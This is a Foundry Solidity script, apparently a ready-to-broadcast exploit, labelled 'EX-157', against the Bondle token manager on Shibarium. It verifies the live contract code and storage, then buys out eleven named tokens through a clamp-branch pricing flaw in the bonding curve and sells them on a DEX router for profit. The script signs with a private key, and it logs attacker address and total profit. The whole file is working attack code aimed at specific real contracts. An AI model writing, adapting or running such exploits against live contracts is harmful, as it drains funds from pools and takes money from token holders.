// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";

interface IBondleManager {
    function tokens(address) external view returns (address token, uint256 tokenbalance, uint256 ethBalance, bool isListed);
    function buy(address tokenAddress) external payable;
}
interface IBancorFormula {
    function computeMintingAmountFromPrice(uint256 b, uint256 supply, uint256 p) external view returns (uint256 k);
    function computePriceForMinting(uint256 b, uint256 supply, uint256 k) external view returns (uint256 p);
}
interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function TRADING_SUPPLY() external view returns (uint256);
}
interface IUniswapV2Router {
    function swapExactTokensForETH(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint256[] memory);
}

/// @notice EX-157 Bondle v2b clamp-branch exploit on Shibarium (chain id 109).
/// Reads PRIVATE_KEY and RPC_URL from env; never stores keys. Default run is simulation (forge script without --broadcast).
/// Broadcast requires submit.sh --broadcast + CONFIRM_BROADCAST=YES + CONFIRM_NO_GO_OVERRIDE=YES.
contract BroadcastBondle is Script {
    address constant MANAGER = 0xc4d1a89d5BCC5A13c59fe2f3820E20B4f5d3095e;
    address constant FORMULA = 0xEE30D66Bd10C4a7077baACeb18A4CFD552B282e0;
    address constant ROUTER  = 0x2875F2D86d83635A859029872e745581530cEec7;
    address constant WBONE   = 0xC76F4c819D820369Fb2d7C1531aB3Bb18e6fE8d8;
    bytes32 constant MANAGER_CODE_HASH = 0xa0a75779e2563a2acaa2a1a778d05304c51ae6203e5e30cb1c7786bf181ab2ca;
    bytes32 constant FORMULA_CODE_HASH = 0xfd60bd67ec9e16a8569e1f06ee4f250bf270238836df32e020d06988a1eb106d;
    uint256 constant MAX_POOL = 2500e18;
    uint256 constant FEE = 1e16; // 1%

    function _profitableTokens() internal pure returns (address[] memory t) {
        t = new address[](11);
        t[0] = 0x9B47038018895e597ea29434Ea9d7cd7aeFa1B58; // DUDS
        t[1] = 0x56af5864E3e36D65D3f544E4B0abc9cB50F81a84; // FLXI
        t[2] = 0x40b2961838F0E13c14Db4745A4F251fcb33C54fe; // Gu
        t[3] = 0xcdF6579A8AF8a87b5055E7e966ec0708F55d1db5; // DRONE
        t[4] = 0x2066F6978Ca77015A06597Edf5fa8Fa74Ea787e5; // DOER
        t[5] = 0x93aB905e838837A0E5ad968610415DBa3EbC5A68; // WOOF
        t[6] = 0x48a5824FB89C8c152F64b530f7EF102Cab37D5ee; // PePe
        t[7] = 0xb3Ecb631d2b5B99359905932aaCb7779C10017cC; // Krypto
        t[8] = 0xe699F305f998428Fe9a464fAf3528C515030294B; // $LTT
        t[9] = 0x013EaECE59cE7BA6f3dEBF12261643b2E517CD7c; // BMFv2
        t[10] = 0x251B571a6A7B6DA48a69DE91c43693d8f3896bc3; // DEN
    }

    function run() external {
        require(block.chainid == 109, "wrong chain: expected Shibarium 109");
        require(keccak256(MANAGER.code) == MANAGER_CODE_HASH, "manager code hash mismatch");
        require(keccak256(FORMULA.code) == FORMULA_CODE_HASH, "formula code hash mismatch");
        address slot2 = address(uint160(uint256(vm.load(MANAGER, bytes32(uint256(2))))));
        require(slot2 == FORMULA, "manager slot2 formula mismatch");
        require(uint256(vm.load(MANAGER, bytes32(uint256(4)))) == 26, "tokenList length != 26 (state changed)");

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        address[] memory toks = _profitableTokens();
        uint256 totalProfit = 0;

        console2.log("chain_id:", block.chainid);
        console2.log("attacker:", attacker);
        console2.log("manager:", MANAGER);
        console2.log("formula:", FORMULA);
        console2.log("manager_balance_wei:", MANAGER.balance);

        vm.startBroadcast(pk);
        for (uint256 i = 0; i < toks.length; i++) {
            address tok = toks[i];
            (address t, uint256 tb, uint256 b, bool listed) = IBondleManager(MANAGER).tokens(tok);
            require(t == tok, "token mismatch");
            require(!listed, "token already listed/migrated");
            require(tb > 0, "tokenbalance zero");
            uint256 supply = IERC20Like(tok).TRADING_SUPPLY() - tb;
            require(MAX_POOL > b, "max pool reached");
            uint256 maxV = (MAX_POOL - b) * 1e18 / (1e18 - FEE);
            uint256 pEf = maxV - maxV * FEE / 1e18;
            uint256 k = IBancorFormula(FORMULA).computeMintingAmountFromPrice(b, supply, pEf);
            require(k > tb, "clamp branch not triggered at live state");
            uint256 P = IBancorFormula(FORMULA).computePriceForMinting(b, supply, tb);
            uint256 fee = P * FEE / 1e18;
            uint256 actual = P + fee;
            require(actual <= maxV, "actual > maxV");
            uint256 beforeBal = attacker.balance;
            IBondleManager(MANAGER).buy{value: maxV}(tok);
            uint256 got = IERC20Like(tok).balanceOf(attacker);
            require(got == tb, "did not receive all trading tokens");
            require(IERC20Like(tok).approve(ROUTER, got), "approve failed");
            address[] memory path = new address[](2);
            path[0] = tok; path[1] = WBONE;
            IUniswapV2Router(ROUTER).swapExactTokensForETH(got, 0, path, attacker, block.timestamp + 1000);
            require(attacker.balance > beforeBal, "trade not profitable at live state");
            uint256 profit = attacker.balance - beforeBal;
            totalProfit += profit;
            console2.log("token:", tok);
            console2.log("  tokenbalance:", tb);
            console2.log("  ethBalance:", b);
            console2.log("  actual_cost_wei:", actual);
            console2.log("  profit_wei:", profit);
        }
        vm.stopBroadcast();
        console2.log("TOTAL_PROFIT_WEI:", totalProfit);
        console2.log("TOTAL_PROFIT_BONE:", totalProfit / 1e18);
    }
}
